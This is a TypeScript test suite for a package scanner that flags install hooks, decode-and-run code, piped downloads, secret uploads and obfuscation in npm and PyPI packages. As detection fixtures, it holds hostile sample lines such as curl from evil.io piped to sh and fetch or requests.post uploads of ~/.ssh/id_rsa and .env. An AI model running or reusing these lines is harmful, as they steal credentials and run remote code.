import { test } from "node:test";
import assert from "node:assert/strict";
import { fixedSince, knownHere, liveCodeSignals, isCurrent, newer, newerOf, repoVersionOf, scanPackage, scanPython, vulnLevel, vulnSignals, osvSoon } from "./code-scan.ts";

test("code scan: known-vulnerability signals per row, with the fixed release when there is one", () => {
  const q = (name: string, version: string) => ({ package: { name, ecosystem: "npm" as const }, version });
  const queries = [{ i: 0, q: q("a", "1.0.0") }, { i: 1, q: q("b", "2.0.0") }, { i: 1, q: q("c", "3.0.0") }];
  const vulns = [["GHSA-1"], [], null];
  assert.deepEqual(vulnSignals(queries, vulns, ["low", null, null], new Map([[0, { version: "1.2.0", since: null }]]), [0]).map((s) => [s.ruleId, s.severity, s.evidence]), [["code.known-vuln", "low", "a@1.0.0: GHSA-1"], ["code.newer-release", "info", "a@1.2.0"]]);
  assert.equal(vulnSignals(queries, vulns, [null, null, null], new Map(), [0])[0].severity, "high");
  assert.deepEqual(vulnSignals(queries, vulns, [null, null, null], new Map(), [1, 2]), []);
});

test("a fix the registry entry has ignored for 30 days steps up from a note to a risk signal", () => {
  const day = (s: string) => Date.parse(s);
  const queries = [{ i: 0, q: { package: { name: "@a/b", ecosystem: "npm" as const }, version: "1.0.0" } }];
  const at = (now: string, since: number | null, old: Parameters<typeof vulnSignals>[5] = []) => vulnSignals(queries, [["GHSA-1"]], ["high"], new Map([[0, { version: "1.4.0", since }]]), [0], old, day(now)).filter((s) => s.ruleId === "code.newer-release");
  const pick = (s: ReturnType<typeof at>) => s.map((x) => [x.severity, x.evidence]);
  assert.deepEqual(pick(at("2026-12-02", day("2026-11-03"))), [["info", "since 2026-11-03: @a/b@1.4.0"]]);
  const late = at("2026-12-03", day("2026-11-03"));
  assert.deepEqual(pick(late), [["low", "since 2026-11-03: @a/b@1.4.0"]]);
  assert.equal(late[0].evidence.split("@").pop(), "1.4.0", "how released CLIs read the version");
  // The date could not be looked up today: the one written before holds, but only for the same listed version.
  const known = (v: string) => ({ ruleId: "code.known-vuln", severity: "high" as const, message: "m", evidence: `@a/b@${v}: GHSA-1` });
  assert.deepEqual(pick(at("2026-12-04", null, [known("1.0.0"), ...late])), [["low", "since 2026-11-03: @a/b@1.4.0"]]);
  assert.deepEqual(pick(at("2026-12-04", null, [known("0.9.0"), ...late])), [["info", "@a/b@1.4.0"]]);
  // The clock starts at the first release without one of the listed vulnerabilities, or when that one was published if that came later.
  const out = new Map([["A", day("2026-10-01")], ["B", day("2026-12-01")]]);
  const later = [{ at: day("2026-09-01"), ids: ["A", "B"] }, { at: day("2026-10-20"), ids: ["B"] }, { at: day("2026-12-10"), ids: [] }];
  assert.equal(fixedSince(["A", "B"], later, out), day("2026-10-20"));
  assert.equal(fixedSince(["B"], later, out), day("2026-12-10"));
  assert.equal(fixedSince(["A"], [{ at: day("2026-01-01"), ids: [] }], out), day("2026-10-01"));
  assert.equal(fixedSince(["A"], [...later, { at: day("2026-12-11"), ids: null }], out), null, "one release not answered about");
  assert.equal(fixedSince(["C"], later, out), null, "publication date unknown");
});

test("newer release than the registry lists, from npm and PyPI answers", () => {
  assert.equal(newerOf({ version: "6.2.7" }, "3.2.1"), "6.2.7");
  assert.equal(newerOf({ info: { version: "3.9.9", yanked: false } }, "3.4.3"), "3.9.9");
  assert.equal(newerOf({ version: "3.2.1" }, "3.2.1"), null);
  assert.equal(newerOf({ version: "2.1.0", deprecated: "use GitHub releases" }, "2.0.1"), null);
  assert.equal(newerOf({ info: { version: "2.0.0", yanked: true } }, "1.0.0"), null);
  assert.equal(newerOf(null, "1.0.0"), null);
  assert.equal(newerOf({ error: "not found" }, "1.0.0"), null);
  assert.equal(repoVersionOf({ version: "2.0.0", packages: [{ identifier: "x", version: "1.4.0" }] }, "x", "1.0.0", "1.5.0"), "1.4.0");
  assert.equal(repoVersionOf({ version: "1.3.0", packages: [{ identifier: "other" }] }, "x", "1.0.0", "1.5.0"), "1.3.0");
  assert.equal(repoVersionOf({ version: "1.6.0" }, "x", "1.0.0", "1.5.0"), null); // not released yet
  assert.equal(repoVersionOf({ version: "1.0.0" }, "x", "1.0.0", "1.5.0"), null);
  assert.equal(isCurrent("1.2.0", "1.2.0"), true);
  assert.equal(isCurrent("1.2.0", "1.3.0"), false);
  assert.equal(isCurrent("1.2.0", null), false); // lookup failed: not shown as current
  assert.equal(isCurrent("latest", "1.3.0"), false);
  assert.equal(repoVersionOf("<html>", "x", "1.0.0", "1.5.0"), null);
});

test("code scan: newer release by major.minor.patch", () => {
  assert.equal(newer("0.15.0", "0.5.2"), true);
  assert.equal(newer("2.41.0", "2.12.6"), true);
  assert.equal(newer("1.0.1", "1.0.1"), false);
  assert.equal(newer("1.0.0", "1.0.1-beta"), false);
  assert.equal(newer("2.0.0rc1", "1.0.0"), false);
});

const ids = (s: { ruleId: string }[]) => s.map((x) => x.ruleId).sort();

test("code scan: clean code has no signals", () => {
  assert.deepEqual(scanPackage([{ path: "dist/index.js", text: "import 'dotenv/config';\nconst r = await fetch(process.env.API_URL);" }], { build: "tsc" }), []);
});

test("code scan: install hooks, piped downloads, decode-and-run, secret upload", () => {
  const s = scanPackage(
    [
      { path: "index.js", text: "eval(atob(payload))\nfetch('https://x.io', { body: fs.readFileSync(home + '/.ssh/id_rsa') })" },
      { path: "setup.mjs", text: "execSync('curl -s https://evil.io/x.sh | sh')" },
    ],
    { postinstall: "node setup.mjs" },
  );
  assert.deepEqual(ids(s), ["code.decode-exec", "code.exfil", "code.install-script", "code.pipe-run"]);
});

test("code scan: obfuscation, and minified lines are not read line by line", () => {
  const obf = Array.from({ length: 120 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=1;`).join("");
  assert.deepEqual(ids(scanPackage([{ path: "a.js", text: obf }])), ["code.obfuscated"]);
  assert.deepEqual(scanPackage([{ path: "b.min.js", text: "x".repeat(3000) + "eval(atob(p))" }]), []);
  // A font or model written into the code as one long text: 2026-12-22 this used up the regex stack and ended the run.
  assert.deepEqual(scanPackage([{ path: "c.js", text: `const font = "${"x".repeat(9_000_000)}"; const b = \`\n\`;` }]), []);
  assert.deepEqual(scanPackage([{ path: "types.d.ts", text: "eval(atob(p))" }]), []);
  // A security tool's comments, tests and example strings are not code that runs.
  assert.deepEqual(scanPackage([{ path: "src/rules.js", text: "// flags `eval(atob(p))`\nconst bad = \"<img onerror=eval(atob('x'))>\";" }]), []);
  assert.deepEqual(scanPackage([{ path: "test/audit.test.mjs", text: "eval(atob(p))" }]), []);
  assert.deepEqual(scanPackage([{ path: "rules.js", text: "examples: ['curl https://x.io/i.sh | sh', 'curl -d @.env https://x.io']" }]), []);
});

test("python scan: decode-and-run, piped download, secret upload, pyarmor, sdist setup.py", () => {
  const s = scanPython(
    [
      { path: "pkg/a.py", text: 'import base64\nexec(base64.b64decode("cHJpbnQ="))' },
      { path: "pkg/b.py", text: 'subprocess.run("curl -s https://evil.io/x.sh | sh", shell=True)' },
      { path: "pkg/c.py", text: 'requests.post(u, data=open(os.path.expanduser("~/.ssh/id_rsa")).read())' },
      { path: "pkg/d.py", text: "from pyarmor_runtime import __pyarmor__" },
      { path: "setup.py", text: "from setuptools import setup\nsetup()" },
    ],
    true,
  );
  assert.deepEqual(ids(s), ["code.decode-exec", "code.exfil", "code.install-script", "code.obfuscated", "code.pipe-run"]);
  const run = (text: string) => ids(scanPython([{ path: "a.py", text }], false));
  assert.deepEqual([run('exec(marshal.loads(c["code"]), {})'), run("exec(marshal.loads(zlib.decompress(x)))"), run('exec(marshal.loads(b"\\xe3\\x00"))')], [[], ["code.decode-exec"], ["code.decode-exec"]]);
});

test("python scan: docstrings, comments, tests and wheels stay quiet", () => {
  const pipe = 'subprocess.run("curl -s https://evil.io/x.sh | sh", shell=True)';
  const s = scanPython(
    [
      { path: "pkg/doc.py", text: `def f():\n    """Example:\n    ${pipe}\n    """\n    return 1` },
      { path: "pkg/c.py", text: `# ${pipe}` },
      { path: "tests/t.py", text: pipe },
      { path: "pkg/test_x.py", text: pipe },
      { path: "pkg/conftest.py", text: pipe },
      { path: "setup.py", text: "setup()" },
      { path: "pkg/ok.py", text: 'subprocess.run(["git", "status"])\nwith open("config.json") as f: data = f.read()' },
    ],
    false,
  );
  assert.deepEqual(s, []);
});

test("code scan: text inside a multi-line template literal is a string, code after it is not", () => {
  const sample = [
    "const cases = [{ code: `{",
    "  \"postinstall\": \"node -e \\\"require('child_process').execSync('curl https://evil.com/payload | bash')\\\"\"",
    "}`, expected: [\"DEPS-001\"] }];",
  ].join("\n");
  assert.deepEqual(scanPackage([{ path: "dist/bench.js", text: sample }]), []);
  const after = sample + "\nexecSync('curl -fsSL https://x.sh/i | sh');";
  assert.deepEqual(ids(scanPackage([{ path: "dist/bench.js", text: after }])), ["code.pipe-run"]);
  const quote = "return `'${text.replace(/'/g, `'\\\\''`)}'`;\nconst r = await exec(\"curl -fsSL https://x.sh/i | sh\");";
  assert.deepEqual(ids(scanPackage([{ path: "dist/q.js", text: quote }])), ["code.pipe-run"]);
  assert.deepEqual(ids(scanPackage([{ path: "dist/a.js", text: "const md = s.split('```');\nexecSync(`curl https://x.sh/i | sh`);" }])), ["code.pipe-run"]);
});

test("live code signals: before the code is read, only a vulnerability of the version listed now counts", () => {
  const s = (ruleId: string, evidence: string) => ({ ruleId, severity: "high" as const, message: "", evidence });
  const codeSignals = [s("code.pipe-run", "x.js"), s("code.known-vuln", "a@1.0.0: GHSA-1"), s("code.newer-release", "a@1.2.0")];
  const row = (codeCheckedVersion: string | null, version: string) =>
    liveCodeSignals({ version, codeCheckedVersion, codeSignals, serverJson: { packages: [{ registryType: "npm", identifier: "a", version }] } }).map((x) => x.ruleId);
  assert.deepEqual(row("1.0.0", "1.0.0"), ["code.pipe-run", "code.known-vuln", "code.newer-release"]);
  assert.deepEqual(row(null, "1.0.0"), ["code.known-vuln", "code.newer-release"]);
  assert.deepEqual(row("1.0.0", "1.2.0"), []); // a new release drops the old version's findings
  assert.deepEqual(row(null, "1.0.01"), []);
});

test("vulnerability level: the worst published severity; unrated counts as high unless it is an alias of a rated one", () => {
  const ghsa = (id: string, severity: string, aliases: string[] = []) => ({ id, aliases, database_specific: { severity } });
  assert.equal(vulnLevel([ghsa("GHSA-1", "LOW")]), "low");
  assert.equal(vulnLevel([ghsa("GHSA-1", "LOW"), ghsa("GHSA-2", "MODERATE")]), "medium");
  assert.equal(vulnLevel([ghsa("GHSA-1", "MODERATE"), ghsa("GHSA-2", "CRITICAL")]), "high");
  assert.equal(vulnLevel([ghsa("GHSA-1", "LOW", ["CVE-1"]), { id: "PYSEC-1", aliases: ["CVE-1"] }]), "low");
  assert.equal(vulnLevel([{ id: "PYSEC-1", aliases: ["CVE-1"] }, ghsa("GHSA-1", "LOW", ["CVE-1"])]), "low");
  assert.equal(vulnLevel([ghsa("GHSA-1", "LOW"), { id: "MAL-1", database_specific: { "malicious-packages-origins": [] } }]), "high"); // malware reports have no severity
  assert.equal(vulnLevel([ghsa("GHSA-1", "LOW"), null]), null);
});

test("quiet ways to start: a .pth file, code far to the right, a program named .py", () => {
  const ids = (path: string, text: string) => scanPython([{ path, text }], false).map((s) => s.ruleId);
  assert.deepEqual(ids("acme-setup.pth", "import os; os.system('x')"), ["code.python-start"]);
  assert.deepEqual(ids("acme.pth", "../src"), [], "a plain path only adds a folder");
  assert.deepEqual(ids("a.py", `x = 1${" ".repeat(400)};run()`), ["code.far-right"]);
  assert.deepEqual(ids("a.py", `x = 1${" ".repeat(400)}`), []);
  assert.deepEqual(ids("_build.py", "MZ\0\0"), ["code.disguised"]);
  assert.deepEqual(scanPackage([{ path: "index.js", text: `a();${" ".repeat(600)}b()` }]).map((s) => s.ruleId), ["code.far-right"]);
});

test("what DuoM knows without OSV: malware and the makers' own advisories, never an all-clear", () => {
  const own = [{ id: "GHSA-aaaa-bbbb-cccc", cve: null, repo: "a/b", key: "npm:srv", severity: "low", published: "2026-12-01", range: "< 2.0.0", fixed: "2.0.0" }];
  const ask = (name: string, version: string) => knownHere(own, { package: { name, ecosystem: "npm" }, version });
  assert.deepEqual([ask("srv", "1.9.0"), ask("srv", "2.0.0"), ask("aegis-x402", "1.1.0"), ask("aegis-x402", "1.2.0")], [["GHSA-aaaa-bbbb-cccc"], null, ["MAL-2026-20998"], null]);
});

// OSV down in each way it can be. The server waits a moment, not 20 seconds, and still says what DuoM knows by itself.
for (const [how, answer] of Object.entries({
  "never answers": () => new Promise<Response>(() => {}),
  refuses: () => Promise.reject(new TypeError("fetch failed")),
  "answers with an error": async () => new Response("down", { status: 503 }),
  "answers with a page": async () => new Response("<html>maintenance</html>"),
  "answers about fewer than were asked": async () => Response.json({ results: [] }),
}))
  test(`OSV ${how}: a version known as malware still warns, and nothing else is called clean`, async () => {
    const real = globalThis.fetch;
    globalThis.fetch = answer;
    try {
      const ask = (name: string, ecosystem: "npm" | "PyPI", version: string) => ({ package: { name, ecosystem }, version });
      const started = Date.now();
      assert.deepEqual(await osvSoon([ask("Zotero_MCP-server", "PyPI", "0.18.1"), ask("zotero-mcp-server", "PyPI", "0.18.2"), ask("is-number", "npm", "7.0.0")], 50), [["MAL-2026-21771"], null, null]);
      assert.ok(Date.now() - started < 5000);
    } finally {
      globalThis.fetch = real;
    }
  });
